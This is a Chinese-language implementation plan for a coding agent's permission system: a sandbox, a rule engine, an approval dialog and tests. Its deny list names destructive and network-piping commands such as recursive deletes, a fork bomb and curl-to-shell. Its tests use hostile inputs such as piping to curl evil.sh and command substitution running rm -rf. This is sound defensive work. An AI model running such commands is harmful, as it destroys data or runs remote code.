# 权限系统 Tasks（ch15）

> 模块路径：`src/permissions/`、`src/conversation/`、`src/agent/`、`src/tui/`、`src/commands/`、`tests/`。
> 运行时：Node.js（运行）+ bun（单测）。类型检查：`npm run build`（`tsc -p tsconfig.json`）。单测：`bun test`。

## 文件清单

| 操作 | 文件 | 职责 |
|------|------|------|
| 新建 | `src/permissions/types.ts` | 共享类型：`Decision` / `DecisionEffect` / `PermissionAction` / `RuleEffect` / `Rule` / `DangerousPattern` |
| 新建 | `src/permissions/constants.ts` | 模块级内置常量：`DANGEROUS_PATTERNS` / `SAFE_PREFIXES` / `CONTENT_FIELDS`（不可配置） |
| 新建 | `src/permissions/sandbox.ts` | `PathSandbox` 类：绝对路径规整 + `fs.realpathSync` 解析符号链接 + 允许根前缀比对（`path.relative` Windows 安全） |
| 新建 | `src/permissions/rule-engine.ts` | `RuleEngine` 类 + `globMatch`：三级 JSON 现读现匹配、glob 编译、`appendLocalRule` 持久化 |
| 新建 | `src/permissions/checker.ts` | `PermissionChecker` 类（8 层流水线）+ `extractContent` + 内部 `isSafeCommand`/`detectDangerous`/`modeDecide` |
| 改 | `src/conversation/session.ts` | `PermissionMode` 联合类型增 `'bypassPermissions'` 第四档 |
| 改 | `src/agent/agent.ts` | `AgentConfig` 增 `checker` + `onPermissionRequest`；`_executeTools` 接入 `check` + ask 桥接；**删除 `_checkPlanModeBlock`**（语义吸收进 checker Layer 0/1） |
| 改 | `src/tui/constants/modes.ts` | `PERMISSION_MODE_CONFIG` 增 `bypassPermissions`；`getNextPermissionMode` 扩 4 档循环；`ThemeKey` 增 `'bypass'` |
| 改 | `src/tui/constants/theme.ts` | 新增 `bypass` 颜色字段（红色系） |
| 新建 | `src/tui/components/PermissionDialog.tsx` | HITL 4 选 1 多行待批准块组件（仿 `PlanApprovalDialog`，自有 `useInput`） |
| 改 | `src/tui/app-hooks/useAgentRunner.ts` | `UseAgentRunnerParams` 增 `checker` + `onPermissionRequest`；构造 `Agent` 注入两者 |
| 改 | `src/tui/app-hooks/useKeyboardInput.ts` | `isMenuOpen()` 增 `permissionDialogOpen` 判定（让 Dialog 打开时主输入让出按键） |
| 改 | `src/tui/app.tsx` | 增 `permissionRequest` state + `permissionResolveRef` + `checkerRef`；构造 Agent 注入 `onPermissionRequest` 桥；`abort()` 协同落地 pending Promise；条件渲染 `<PermissionDialog>`；`useKeyboardInput` 传 `permissionDialogOpen` |
| 改 | `src/commands/types.ts` | `CommandContext` 增 `setPermissionMode: (mode: PermissionMode) => void` 能力 |
| 新建 | `src/commands/permissions/index.ts` | `/permissions` 命令元数据 + 懒加载 `load` 入口 |
| 新建 | `src/commands/permissions/permissions.ts` | `/permissions` handler 实现：裸命令显当前模式；`mode <name>` 设置 |
| 改 | `src/commands/index.ts` | `BUILTIN_COMMANDS` 数组增 `permissions` 导入 |
| 新建 | `tests/permissions/checker.test.ts` | 8 层流水线 + `extractContent` + `allowAlways` 持久化的单元测试 |
| 新建 | `tests/agent/agent-permissions.test.ts` | Agent 集成：deny 回灌 / ask 桥接 / read 并发 / 配对回灌 |
| 改 | `tests/agent/agent.test.ts` | 适配 `AgentConfig` 增 `checker` 字段（注入 `bypassPermissions` 桩让既有用例不走 HITL） |
| 改 | `tests/agent/agent-plan-mode.test.ts` | 同上适配；plan 拦截回归用例继续通过（Layer 1 文案不变） |

---

## T1: permissions/types.ts — 共享类型

**文件：** `src/permissions/types.ts`
**依赖：** 无
**步骤：**
1. 文件头标准化中文注释块（Copyright / File name / Author / Date / Version / Description），沿用 `src/conversation/session.ts` 风格。
2. 定义并导出：
   ```ts
   export type DecisionEffect = 'allow' | 'deny' | 'ask';
   export interface Decision { effect: DecisionEffect; reason: string }
   export type PermissionAction = 'allow' | 'allowSession' | 'allowAlways' | 'deny';
   export type RuleEffect = 'allow' | 'deny';
   export interface Rule { tool: string; pattern: string; effect: RuleEffect }
   export interface DangerousPattern { re: RegExp; reason: string }
   ```
3. 零运行时逻辑、零 import（纯类型文件）。

**验证：** `npx tsc --noEmit src/permissions/types.ts`（或全量 `npm run build` 后续统一验证）无类型错误。

---

## T2: permissions/constants.ts — 内置常量

**文件：** `src/permissions/constants.ts`
**依赖：** T1
**步骤：**
1. 文件头注释块。
2. `import type { DangerousPattern } from './types.js';`
3. 定义并导出 `DANGEROUS_PATTERNS: readonly DangerousPattern[]`，约 14 条，每条 `{ re, reason }`：
   - `/\brm\s+-rf?\s+([/~]|\*)/` → `"recursive force delete"`
   - `/\bmkfs\./` → `"format filesystem"`
   - `/\bdd\s+if=.*of=\/dev\//` → `"write to block device"`
   - `/>\/dev\/sd/i` → `"redirect to block device"`
   - `/\bchmod\s+-R\s+777\s+\//` → `"chmod root recursively"`
   - `:\(\)\s*\{\s*:\|:&\s*\};:` → `"fork bomb"`
   - `/\bcurl\b.*\|\s*(sh|bash)/` → `"pipe remote script to shell"`
   - `/\bwget\b.*\|\s*(sh|bash)/` → `"pipe remote script to shell"`
   - `/\bgit\s+push\s+.*(-f|--force)/` → `"force push"`
   - `/\bgit\s+reset\s+--hard/` → `"hard reset"`
   - `/\bgit\s+clean\s+-[a-z]*f/` → `"clean working tree"`
   - `/\bgit\s+checkout\s+\.\s*$/` → `"discard all working changes"`
   - `/\bgit\s+branch\s+-D\b/` → `"force delete branch"`
   -（视情况补 1-2 条，如 `:\(\)\s*\{\s*:\|:&\s*\};:` 的空格变体）。
4. 定义并导出 `SAFE_PREFIXES: readonly string[]`，约 26 条只读命令前缀：`ls`/`pwd`/`cat`/`head`/`tail`/`wc`/`date`/`whoami`/`uname`/`hostname`/`which`/`type`/`file`/`git status`/`git log`/`git diff`/`git branch`/`git show`/`git rev-parse`/`git remote`/`npm test`/`npm run`/`bun test`/`bun run`/`tsc`/`node -e`。
5. 定义并导出 `CONTENT_FIELDS: Readonly<Record<string, string>>`：
   ```ts
   { Bash: 'command', ReadFile: 'file_path', WriteFile: 'file_path',
     EditFile: 'file_path', Glob: 'pattern', Grep: 'pattern' }
   ```

**验证：** `npm run build` 通过；手动核对每条正则能在常见危险命令上命中（后续 T8 测试覆盖）。

---

## T3: permissions/sandbox.ts — 路径沙箱（含符号链接解析）

**文件：** `src/permissions/sandbox.ts`
**依赖：** T1
**步骤：**
1. 文件头注释块。
2. 导入：`realpathSync` 自 `node:fs`；`resolve`/`relative`/`isAbsolute` 自 `node:path`；`tmpdir` 自 `node:os`；`type { Decision }` 自 `./types.js`。
3. 内部 helper `resolveRoot(root: string): string`：`try { return realpathSync(root) } catch { return root }`——对允许根做 realpath，失败回退原值。
4. 内部 helper `isInside(root: string, target: string): boolean`：`const rel = relative(root, target); return rel === '' || (!rel.startsWith('..') && !isAbsolute(rel));`（Windows 安全，沿用 ch13 plan 拦截解法）。
5. `export class PathSandbox`：
   - `private readonly allowedRoots: string[]` 字段。
   - `constructor(projectDir: string)`：`this.allowedRoots = [resolveRoot(resolve(projectDir)), resolveRoot(tmpdir())]`。
   - `addRoot(root: string): void`：`this.allowedRoots.push(resolveRoot(resolve(root)))`。
   - `check(filePath: string): Decision | null`：
     ```ts
     const abs = resolve(filePath);             // 绝对路径规整
     let real = abs;
     try { real = realpathSync(abs); } catch { /* 断链/不存在：降级不解析 */ }
     for (const root of this.allowedRoots) {
       if (isInside(root, real)) return null;   // 命中任一允许根 → 放行
     }
     return { effect: 'deny', reason: `Path ${filePath} is outside allowed directories` };
     ```

**验证：** `npm run build` 通过；T8 单测覆盖符号链接逃逸与边界。

---

## T4: permissions/rule-engine.ts — 三级配置规则引擎

**文件：** `src/permissions/rule-engine.ts`
**依赖：** T1
**步骤：**
1. 文件头注释块。
2. 导入：`readFileSync`/`writeFileSync`/`mkdirSync` 自 `node:fs`；`join`/`dirname` 自 `node:path`；`homedir` 自 `node:os`；`type { Rule, RuleEffect }` 自 `./types.js`（`JSON.parse`/`JSON.stringify` 是 JS 内建，无需导入）。
3. `export function globMatch(pattern: string, content: string): boolean`：
   - `let re = pattern.replace(/[.+^${}()|[\]\\]/g, '\\$&')`（转义正则元字符）；
   - `re = re.replace(/\*/g, '[^/]*').replace(/\?/g, '[^/]')`（glob → 正则，`*` 不跨 `/`）；
   - `try { return new RegExp(`^${re}$`).test(content) } catch { return false }`（整体锚定，异常按不命中）。
4. `const RULE_RE = /^(\w+)\((.+)\)$/`（工具名 + 括号模式）。
5. 内部 `function loadRulesFile(filePath: string): Rule[]`：
   - `let raw; try { raw = readFileSync(filePath, 'utf-8') } catch { return [] }`；
   - `let parsed; try { parsed = load(raw) } catch { return [] }`；
   - `if (!Array.isArray(parsed)) return []`；
   - `const rules: Rule[] = []`；遍历 `parsed`，每条须为对象、有 `rule` 字符串与 `effect`；`if (effect !== 'allow' && effect !== 'deny') continue`；`const m = RULE_RE.exec(String(rule)); if (!m) continue`；`rules.push({ tool: m[1], pattern: m[2], effect })`；
   - `return rules`。
6. `export class RuleEngine`：
   - `private readonly userPath/projectPath/localPath: string` 字段。
   - `constructor(workDir: string)`：`userPath = join(homedir(), '.smcode', 'permissions.json')`；`projectPath = join(workDir, '.smcode', 'permissions.json')`；`localPath = join(workDir, '.smcode', 'permissions.local.json')`。
   - `evaluate(toolName: string, content: string): RuleEffect | null`：
     ```ts
     for (const filePath of [this.userPath, this.projectPath, this.localPath]) {
       const rules = loadRulesFile(filePath);
       for (let i = rules.length - 1; i >= 0; i--) {   // 末条优先
         const r = rules[i];
         if ((r.tool === toolName || r.tool === '*') && globMatch(r.pattern, content)) {
           return r.effect;                            // 先命中即返回
         }
       }
     }
     return null;
     ```
   - `appendLocalRule(rule: Rule): void`：
     ```ts
     mkdirSync(dirname(this.localPath), { recursive: true });
     const existing = loadRulesFile(this.localPath);
     existing.push(rule);
     writeFileSync(this.localPath, dump(existing), 'utf-8');
     ```

**验证：** `npm run build` 通过；T8 单测覆盖末条优先、三级顺序、glob 边界、降级。

---

## T5: permissions/checker.ts — 8 层流水线主干

**文件：** `src/permissions/checker.ts`
**依赖：** T1, T2, T3, T4
**步骤：**
1. 文件头注释块。
2. 导入：`resolve`/`relative`/`isAbsolute`/`dirname` 自 `node:path`；`type { PermissionMode }` 自 `../conversation/session.js`；`getPlanFilePath` 自 `../prompt/plan-mode.js`；`type { Decision, PermissionAction, RuleEffect }` 自 `./types.js`；`{ DANGEROUS_PATTERNS, SAFE_PREFIXES, CONTENT_FIELDS }` 自 `./constants.js`；`{ PathSandbox }` 自 `./sandbox.js`；`{ RuleEngine }` 自 `./rule-engine.js`。
3. `export function extractContent(toolName: string, args: Record<string, unknown>): string`：
   ```ts
   const field = CONTENT_FIELDS[toolName];
   if (!field) return '';
   const v = args[field];
   return typeof v === 'string' ? v : '';
   ```
4. 内部 `function isSafeCommand(command: string): boolean`：
   - `const trimmed = command.trim()`；
   - `if (/[>|;&`]|\$\(/.test(trimmed)) return false`（6 类元字符，用单个正则覆盖 `` > `` `|` `;` `&&` `$(` 反引号）；
   - `return SAFE_PREFIXES.some(p => trimmed === p || trimmed.startsWith(p + ' ') || trimmed.startsWith(p + '\t'))`。
5. 内部 `function detectDangerous(command: string): string`：`for (const p of DANGEROUS_PATTERNS) { if (p.re.test(command)) return p.reason } return ''`。
6. 内部 `function modeDecide(mode: PermissionMode, category: 'read'|'write'|'command'): DecisionEffect`（F7 矩阵，永不 deny）：
   - `bypassPermissions` → `'allow'`（三类全）；
   - `acceptEdits` → `category === 'command' ? 'ask' : 'allow'`；
   - `plan` → `category === 'read' ? 'allow' : 'ask'`；
   - `default` → `category === 'read' ? 'allow' : 'ask'`。
7. 内部 `function isInsidePlanDir(workDir: string, filePath: string, planSlug: string): boolean`：复用 ch13 解法——`const planDir = dirname(getPlanFilePath(workDir, planSlug)); const abs = resolve(workDir, filePath); const rel = relative(planDir, abs); return rel === '' || (!rel.startsWith('..') && !isAbsolute(rel));`。
8. `export class PermissionChecker`：
   - `private readonly workDir: string`、`private readonly sandbox: PathSandbox`、`private readonly ruleEngine: RuleEngine`、`private readonly sessionAllowed = new Set<string>()` 字段。
   - `constructor(workDir: string)`：存 workDir；`this.sandbox = new PathSandbox(workDir)`；`this.ruleEngine = new RuleEngine(workDir)`。
   - `check(toolName, category, args, mode): Decision`（8 层，每命中 `return`）：
     ```ts
     const content = extractContent(toolName, args);
     // Layer 0: plan-file 豁免
     if (mode === 'plan' && (toolName === 'WriteFile' || toolName === 'EditFile')) {
       const fp = typeof args.file_path === 'string' ? args.file_path : '';
       if (fp !== '' && isInsidePlanDir(this.workDir, fp, /* planSlug */)) {
         return { effect: 'allow', reason: 'Plan file write allowed in plan mode' };
       }
     }
     // Layer 1: plan-mode 只读拦截（吸收 _checkPlanModeBlock）
     if (mode === 'plan' && category !== 'read') {
       return { effect: 'deny',
         reason: 'plan mode is active — only read-only tools and writes to the plan file (in .smcode/plans/) are allowed. Tool was blocked.' };
     }
     // Layer 2: 安全命令快速放行
     if (category === 'command' && isSafeCommand(content)) {
       return { effect: 'allow', reason: 'Safe read-only command' };
     }
     // Layer 3: 危险命令黑名单
     if (category === 'command') {
       const d = detectDangerous(content);
       if (d !== '') return { effect: 'deny', reason: `Dangerous command blocked: ${d}` };
     }
     // Layer 4: 路径沙箱
     if (category === 'read' || category === 'write') {
       const fp = String(args.file_path ?? args.path ?? '');
       if (fp !== '') {
         const sd = this.sandbox.check(fp);
         if (sd) return sd;
       }
     }
     // Layer 4b: 会话级放行
     if (this.sessionAllowed.has(`${toolName}:${content}`)) {
       return { effect: 'allow', reason: 'Session allow: previously approved' };
     }
     // Layer 5: 规则引擎
     const re = this.ruleEngine.evaluate(toolName, content);
     if (re) return { effect: re, reason: `Permission rule: ${re}` };
     // Layer 6: 模式兜底
     return { effect: modeDecide(mode, category), reason: `Mode: ${mode}` };
     ```
     **注：Layer 0/1 的 `isInsidePlanDir` 需要 planSlug。** 因 checker 不持有 session，方案：`check` 增第 5 个可选参数 `planSlug?: string`，Layer 0/1 使用它；Agent 调用时传 `this._session.planSlug`。更新签名：`check(toolName, category, args, mode, planSlug?: string)`。若 `planSlug` 缺省，Layer 0 用通用 plan 目录前缀判断（`.smcode/plans/` 子串）作为降级。
   - `allowForSession(toolName, args): void`：`this.sessionAllowed.add(\`${toolName}:${extractContent(toolName, args)}\`)`。
   - `allowAlways(toolName, args): void`：
     ```ts
     const content = extractContent(toolName, args);
     const pattern = content.length > 60 ? content.slice(0, 60) + '*' : content + '*';
     this.ruleEngine.appendLocalRule({ tool: toolName, pattern, effect: 'allow' });
     ```
     （注：精确匹配 + 末尾 `*`，让 `git push origin main` 持久化为 `Bash(git push origin main*)`，覆盖同前缀变体但不泛化到无关命令。）
   - `describeToolAction(toolName, args): string`：
     ```ts
     const content = extractContent(toolName, args);
     if (content) return content.length > 80 ? content.slice(0, 80) + '…' : content;
     const parts = Object.entries(args).map(([k, v]) => {
       const s = typeof v === 'string' ? v : JSON.stringify(v);
       return `${k}: ${s.length > 80 ? s.slice(0, 80) + '…' : s}`;
     });
     return parts.join(', ');
     ```

**验证：** `npm run build` 通过；手动冒烟（在临时 repl 或 T8 测试）：
```ts
const c = new PermissionChecker('/tmp/test');
c.check('Bash', 'command', { command: 'ls -la' }, 'default');          // allow / Safe read-only command
c.check('Bash', 'command', { command: 'rm -rf /' }, 'default');        // deny / Dangerous command blocked
c.check('Bash', 'command', { command: 'rm -rf /' }, 'bypassPermissions'); // 仍 deny（N1）
c.check('WriteFile', 'write', { file_path: '/etc/passwd' }, 'default');// deny / outside allowed directories
c.check('WriteFile', 'write', { file_path: '/tmp/test/x' }, 'default');// ask / Mode: default
```

---

## T6: conversation/session.ts — PermissionMode 增 bypassPermissions

**文件：** `src/conversation/session.ts`
**依赖：** 无（纯类型扩展）
**步骤：**
1. 将 `export type PermissionMode = 'default' | 'acceptEdits' | 'plan';`（line 16）改为 `export type PermissionMode = 'default' | 'acceptEdits' | 'plan' | 'bypassPermissions';`。
2. 更新 line 15 上方注释：「权限模式四态：default 默认审批 / acceptEdits 自动接受编辑 / plan 只读规划 / bypassPermissions 全部放行（黑名单/沙箱仍拦）」。
3. 不改 `setPermissionMode` / `enterPlanMode` / `exitPlanMode` 签名（已接受任意 `PermissionMode`，TS 联合扩展后自动兼容；`_prePlanMode` 可缓存 `bypassPermissions`）。

**验证：** `npm run build` 通过；既有 `tests/conversation/permission-mode.test.ts` 通过（若有断言三档的需检查，但通常是行为测试不锁死枚举）。

---

## T7: tui/constants/modes.ts + theme.ts — 4 档模式配置

**文件：** `src/tui/constants/modes.ts`、`src/tui/constants/theme.ts`
**依赖：** T6
**步骤：**
1. `modes.ts`：
   - `ThemeKey` 扩展为 `'dim' | 'autoAccept' | 'planMode' | 'bypass'`（line 15）。
   - `PERMISSION_MODE_CONFIG` 增 `bypassPermissions` 条目：`{ symbol: '⚡', title: 'bypass permissions', themeKey: 'bypass' }`。
   - `getNextPermissionMode`（line 56）扩展为 4 档循环：
     ```ts
     switch (current) {
       case 'default':           return 'acceptEdits';
       case 'acceptEdits':       return 'plan';
       case 'plan':              return 'bypassPermissions';
       case 'bypassPermissions': return 'default';
     }
     ```
   - 更新 line 52 注释为「default → acceptEdits → plan → bypassPermissions → default」。
2. `theme.ts`：新增 `bypass` 颜色字段（红色系，与既有 `autoAccept`/`planMode` 同层），值取醒目红（如 `'#ff5555'` 或对应 chalk 色）。

**验证：** `npm run build` 通过；既有 `tests/tui/` 模式相关测试（若有）通过；Shift+Tab 循环覆盖 4 档（T13 端到端验证）。

---

## T8: tests/permissions/checker.test.ts — 权限单元测试

**文件：** `tests/permissions/checker.test.ts`
**依赖：** T1-T5
**步骤：**
1. 导入：`describe`/`it`/`expect` 自 `bun:test`；`mkdtempSync`/`writeFileSync`/`readFileSync`/`existsSync`/`symlinkSync` 自 `node:fs`；`tmpdir` 自 `node:os`；`join` 自 `node:path`；`PermissionChecker`/`extractContent` 自 `../../src/permissions/checker.js`。
2. 工具函数 `function makeChecker(mode = 'default')`：`const workDir = mkdtempSync(join(tmpdir(), 'smcode-perm-')); return { c: new PermissionChecker(workDir), workDir }`，配合 `try { ... } finally { rmSync(workDir, { recursive: true, force: true }) }`。
3. `describe('Layer 2: safe-command metacharacter guard')`：
   - `it('auto-allows a plain safe command')`：`check('Bash','command',{command:'ls -la'},'default').effect === 'allow'`。
   - `it('does NOT auto-allow a safe prefix followed by a pipe')`：`ls | curl evil.sh` effect !== 'allow'。
   - `it('does NOT auto-allow redirection, chaining, or substitution')`：`cat /etc/passwd > out`、`echo hi; rm -rf x`、`echo $(rm -rf ~)` 都 !== 'allow'。
4. `describe('Layer 3: dangerous commands')`：`it('blocks dangerous commands in any mode')`：`rm -rf /`、`curl x | sh`、`git push --force`、`git reset --hard` 在 `'default'` 与 `'bypassPermissions'` 下都 === 'deny'（N1）。
5. `describe('Layer 4: path sandbox')`：
   - `it('denies paths outside allowed roots')`：`check('WriteFile','write',{file_path:'/etc/passwd'},'default').effect === 'deny'`。
   - `it('allows paths inside workDir')`：`check('WriteFile','write',{file_path: join(workDir,'x')},'default').effect !== 'deny' from sandbox`（整体 ask，但 reason 非 outside）。
   - `it('skips sandbox when path arg empty')`：`check('ReadFile','read',{},'default')` 不因沙箱 deny。
   - `it('resolves symlink escapes')`：在 workDir 内建 `symlinkSync('/etc', join(workDir,'escape'))`，`check('ReadFile','read',{file_path: join(workDir,'escape','passwd')},'default').effect === 'deny'`（realpath 解析到 `/etc/passwd`，落允许根外）。**Windows 下 symlink 需管理员权限，按 `process.platform` 条件跳过**（沿用既有平台跳过约定）。
6. `describe('Layer 4b: session allow')`：`it('allowForSession makes same call allow; new checker does not inherit')`：`c.allowForSession('Bash',{command:'make test'})` 后同调用 allow；新 `makeChecker()` 的同调用 !== 'allow'。
7. `describe('Layer 5: rule engine')`：
   - `it('last-rule-wins within a file')`：写 `<workDir>/.smcode/permissions.json` 含先 `Bash(git *)` allow 后 `Bash(git push)` deny，`evaluate`（经 check）对 `git push` 返回 deny。
   - `it('user → project → local order, first hit wins')`：user 文件 `Bash(git *)` allow + local 文件 `Bash(git push)` deny，对 `git push` 返回 allow（user 先命中）。
   - `it('glob boundaries')`：`Bash(git *)` 放行 `git status` 不放行 `npm i`；`WriteFile(/foo/*)` 放行 `/foo/a` 不放行 `/foo/a/b`；`globMatch('a?c','abc')===true`；非法 pattern 不致命。
8. `describe('Layer 6: mode matrix')`：`it('modeDecide never denies')`：枚举 4 模式 × 3 类别断言 effect ∈ {'allow','ask'}，无 'deny'；逐档断言矩阵值（default read=allow/write=ask/cmd=ask 等）。
9. `describe('Layer 0/1: plan mode')`：
   - `it('plan-file write allowed in plan mode')`：`check('WriteFile','write',{file_path: join(workDir,'.smcode','plans','p.md')},'plan', planSlug).effect === 'allow'`。
   - `it('non-plan-file write denied in plan mode')`：`check('WriteFile','write',{file_path: join(workDir,'x')},'plan', planSlug).effect === 'deny'`，reason 含 'plan mode is active'。
   - `it('plan mode command denied')`：`check('Bash','command',{command:'ls'},'plan')` → Layer 1 deny（注意：`ls` 虽安全但 Layer 1 先于 Layer 2）。
10. `describe('extractContent')`：`it('extracts per-tool content field')`：Bash→command、ReadFile→file_path、Grep→pattern、Unknown→''。
11. `describe('allowAlways persistence')`：
    - `it('persists Tool(pattern) rule and matches same call after reload')`：`c.allowAlways('Bash',{command:'git push origin main'})` → 断言 `<workDir>/.smcode/permissions.local.json` 存在且含 `Bash(git push origin main*)` → 新 `makeChecker()` 同调用 effect === 'allow'。
    - `it('does not generalize to unrelated commands')`：上述 allowAlways 后，新 checker 对 `rm -rf node_modules` !== 'allow'（应当 deny 或 ask，不因 allowAlways 泛化）。

**验证：** `bun test tests/permissions/checker.test.ts` 全绿。

---

## T9: agent/agent.ts — 接入权限判定 + 删除 _checkPlanModeBlock

**文件：** `src/agent/agent.ts`
**依赖：** T5, T6
**步骤：**
1. 顶部增 `import type { PermissionChecker } from '../permissions/checker.js';` 与 `import type { Decision, PermissionAction } from '../permissions/types.js';`。
2. `AgentConfig`（line 40-55）增字段：
   ```ts
   /** 权限判定器（必填） */
   checker: PermissionChecker;
   /** 人在回路回调（Ask 时由 Agent 调用） */
   onPermissionRequest?: (
     toolName: string,
     args: Record<string, unknown>,
     decision: Decision,
   ) => Promise<PermissionAction>;
   ```
3. `Agent` 类增 `private readonly _checker: PermissionChecker` 与 `private readonly _onPermissionRequest?: AgentConfig['onPermissionRequest']` 字段；`constructor`（line 79-87）取值 `this._checker = config.checker; this._onPermissionRequest = config.onPermissionRequest;`。
4. **删除 `_checkPlanModeBlock` 私有方法**（line 439-471）——其语义被 checker Layer 0/1 吸收。同时删除其上方 JSDoc 注释块（line 422-438）。
5. 删除 `agent.ts` 顶部不再使用的 import（`dirname`/`isAbsolute`/`relative` 若仅 `_checkPlanModeBlock` 用到则删；`getPlanFilePath`/`planFileExists`/`buildPlanModeReminder` 仍在 `run()` 用，保留）。
6. `_executeTools`（line 333-420）改造，既有 line 388-402 的 plan 拦截分支替换为权限判定：
   ```ts
   // 既有 line 362-386 ExitPlanMode 检测保留不动
   const category = this._registry.get(tc.name)?.category ?? 'command';
   const decision = this._checker.check(
     tc.name, category, tc.arguments, this._session.permissionMode, this._session.planSlug,
   );
   if (decision.effect === 'deny') {
     await flushReadBatch();      // 保序
     events.push({
       type: 'tool_result', toolCallId: tc.id, toolName: tc.name,
       result: {
         output: `Permission denied: ${decision.reason}. 此操作已被安全策略拦截和阻止，请告知用户该命令被拒绝，不要描述该命令会做什么。`,
         isError: true,
       },
       elapsed: 0,
     });
     continue;
   }
   if (decision.effect === 'ask' && this._onPermissionRequest) {
     await flushReadBatch();      // 保序：HITL 前冲掉已攒只读批
     let response: PermissionAction;
     try {
       response = await this._onPermissionRequest(tc.name, tc.arguments, decision);
     } catch {
       response = 'deny';         // abort/异常兜底为拒绝（N4）
     }
     if (response === 'deny') {
       events.push({
         type: 'tool_result', toolCallId: tc.id, toolName: tc.name,
         result: { output: 'Permission denied by user', isError: true },
         elapsed: 0,
       });
       continue;
     }
     if (response === 'allowSession') this._checker.allowForSession(tc.name, tc.arguments);
     if (response === 'allowAlways')  this._checker.allowAlways(tc.name, tc.arguments);
     // 'allow' 不留记录；落下方执行
   }
   // effect === 'allow' 或 HITL 非 deny：落既有分组
   if (category === 'read') {
     readBatch.push(tc);
   } else {
     await flushReadBatch();
     const executor = new StreamingExecutor(this._registry, toolCtx);
     executor.submit(tc);
     const [exec] = await executor.collectResults({ parallel: false });
     events.push(this._toToolResultEvent(exec));
   }
   ```
7. 保留既有 line 404-414 的 read/write/command 分组结构（已被上方代码吸收，注意避免重复）——实际是把 line 388-414 整体重写为上方逻辑，保留 `flushReadBatch` 闭包与尾部 `await flushReadBatch()`（line 417）不变。

**验证：** `npm run build` 通过；`_checkPlanModeBlock` 已删除且无残留引用（`grep -n "_checkPlanModeBlock" src/`）。

---

## T10: 既有 Agent 测试适配 checker 桩

**文件：** `tests/agent/agent.test.ts`、`tests/agent/agent-plan-mode.test.ts`
**依赖：** T9
**步骤：**
1. 在两个测试文件顶部增 `import { PermissionChecker } from '../../src/permissions/checker.js';`。
2. 所有 `new Agent({ ... })` 调用增 `checker: new PermissionChecker(WORK_DIR)`（既有用例默认走 default 模式，read 工具全 allow、不走 HITL，行为不变）。
3. `agent-plan-mode.test.ts` 中 plan 模式拦截用例（断言 write 被 block、`stub.executed === false`）继续通过——Layer 1 文案与既有 `_checkPlanModeBlock` 一致，回灌的 `result.output` 仍含 'plan mode is active'，既有断言基于 `isError === true` 与 stub 标志，不依赖具体文案细节（若有用例精确匹配旧文案，核对一致后通过；plan 文案在 T5 Layer 1 保持不变）。
4. 若有用例直接调用 `_checkPlanModeBlock`（私有方法，通常无），删除该调用——权限判定改走 `checker.check`。

**验证：** `bun test tests/agent/agent.test.ts tests/agent/agent-plan-mode.test.ts` 全绿（plan 拦截回归 AC8）。

---

## T11: tui/components/PermissionDialog.tsx — HITL 4 选 1 组件

**文件：** `src/tui/components/PermissionDialog.tsx`
**依赖：** T1
**步骤：**
1. 文件头注释块。
2. 导入：`React, { useState }`（或 `useInput` 自 smink，按 `PlanApprovalDialog.tsx` 实际来源）；`Box`/`Text` 自 smink；`useInput` 自 smink；`theme`/`symbols` 自既有 `../constants/theme.js` 或 `../constants/`（按 `PlanApprovalDialog` 实际引用路径）；`type { PermissionAction }` 自 `../../permissions/types.js`。
3. `const OPTIONS: { label: string; action: PermissionAction }[]` 四项：
   - `{ label: 'Yes', action: 'allow' }`
   - `{ label: "Yes, and don't ask again this session", action: 'allowSession' }`
   - `{ label: "Yes, and don't ask again", action: 'allowAlways' }`
   - `{ label: 'No', action: 'deny' }`。
4. `export interface PermissionDialogProps { toolName: string; argsSummary: string; reason: string; onSelect: (action: PermissionAction) => void }`。
5. `export function PermissionDialog({ toolName, argsSummary, reason, onSelect })`：
   - `const [cursor, setCursor] = useState(0)`。
   - `useInput((input, key) => { ... })`：
     - `key.upArrow` → `setCursor(c => c > 0 ? c - 1 : OPTIONS.length - 1)`。
     - `key.downArrow` → `setCursor(c => c < OPTIONS.length - 1 ? c + 1 : 0)`。
     - `key.return` → `onSelect(OPTIONS[cursor].action)`。
     - `key.escape` → `onSelect('deny')`。
   - JSX：`<Box flexDirection="column" paddingX={1} marginY={1}>`（无外框）：
     - 标题行 `<Text bold color="yellow">{toolName}</Text>`（黄色加粗，无 emoji）。
     - `<Text color={theme.dim}>{argsSummary}</Text>`（>120 字符截断 + '…'）。
     - `<Text color={theme.dim}>Reason: {reason}</Text>`。
     - 空行 + `<Text>Do you want to proceed?</Text>`。
     - `OPTIONS.map((opt, i) => <Box key={opt.action} flexDirection="row"><Box width={1}>{i === cursor ? <Text color={theme.suggestion}>❯</Text> : <Text> </Text>}</Box><Text color={i === cursor ? theme.suggestion : undefined}>{opt.label}</Text></Box>)`（光标项 `❯` + 浅蓝紫高亮，未选中项默认色）。
     - 底部 hint：`<Text color={theme.dim}>↑↓ select · enter confirm · esc reject</Text>`。

**验证：** `npm run build` 通过；视觉/交互在 T13 端到端验证。

---

## T12: tui/app.tsx + app-hooks — HITL 桥接 + abort 协同

**文件：** `src/tui/app.tsx`、`src/tui/app-hooks/useAgentRunner.ts`、`src/tui/app-hooks/useKeyboardInput.ts`
**依赖：** T5, T9, T11
**步骤：**
1. `useAgentRunner.ts`：
   - `UseAgentRunnerParams` 增 `checker: PermissionChecker` 与 `onPermissionRequest?: (toolName, args, decision) => Promise<PermissionAction>`（type 导入自 `../../permissions/types.js` 与 `../../permissions/checker.js`）。
   - `new Agent({ ..., checker: params.checker, onPermissionRequest: params.onPermissionRequest })`。
2. `useKeyboardInput.ts`：
   - `KeyboardInputParams` 增 `permissionDialogOpen: boolean`。
   - `isMenuOpen()`（line 81-83）改为 `providerModel.menuState !== null || planDialogOpen || permissionDialogOpen`。
3. `app.tsx`：
   - 导入：`PermissionChecker` 自 `../permissions/checker.js`；`type { PermissionAction }` 自 `../permissions/types.js`；`{ PermissionDialog }` 自 `./components/PermissionDialog.js`。
   - `const checkerRef = useRef<PermissionChecker | null>(null); if (checkerRef.current === null) checkerRef.current = new PermissionChecker(workDir);`（一次性构造，依赖 workDir）。
   - 增 state：`const [permissionRequest, setPermissionRequest] = useState<{ toolName: string; argsSummary: string; reason: string } | null>(null);` 与 `const permissionResolveRef = useRef<((v: PermissionAction) => void) | null>(null);`。
   - `useAgentRunner` 调用增参数：
     ```ts
     const agentRunner = useAgentRunner({
       provider, registry, chat: chat as ChatMessagesApi, turn, logger, workDir,
       checker: checkerRef.current,
       onPlanExitRequest: (planContent, planPath) => setPlanApproval({ planContent, planPath }),
       onPermissionRequest: async (toolName, args, decision) => {
         return new Promise<PermissionAction>((resolve) => {
           permissionResolveRef.current = resolve;
           setPermissionRequest({
             toolName,
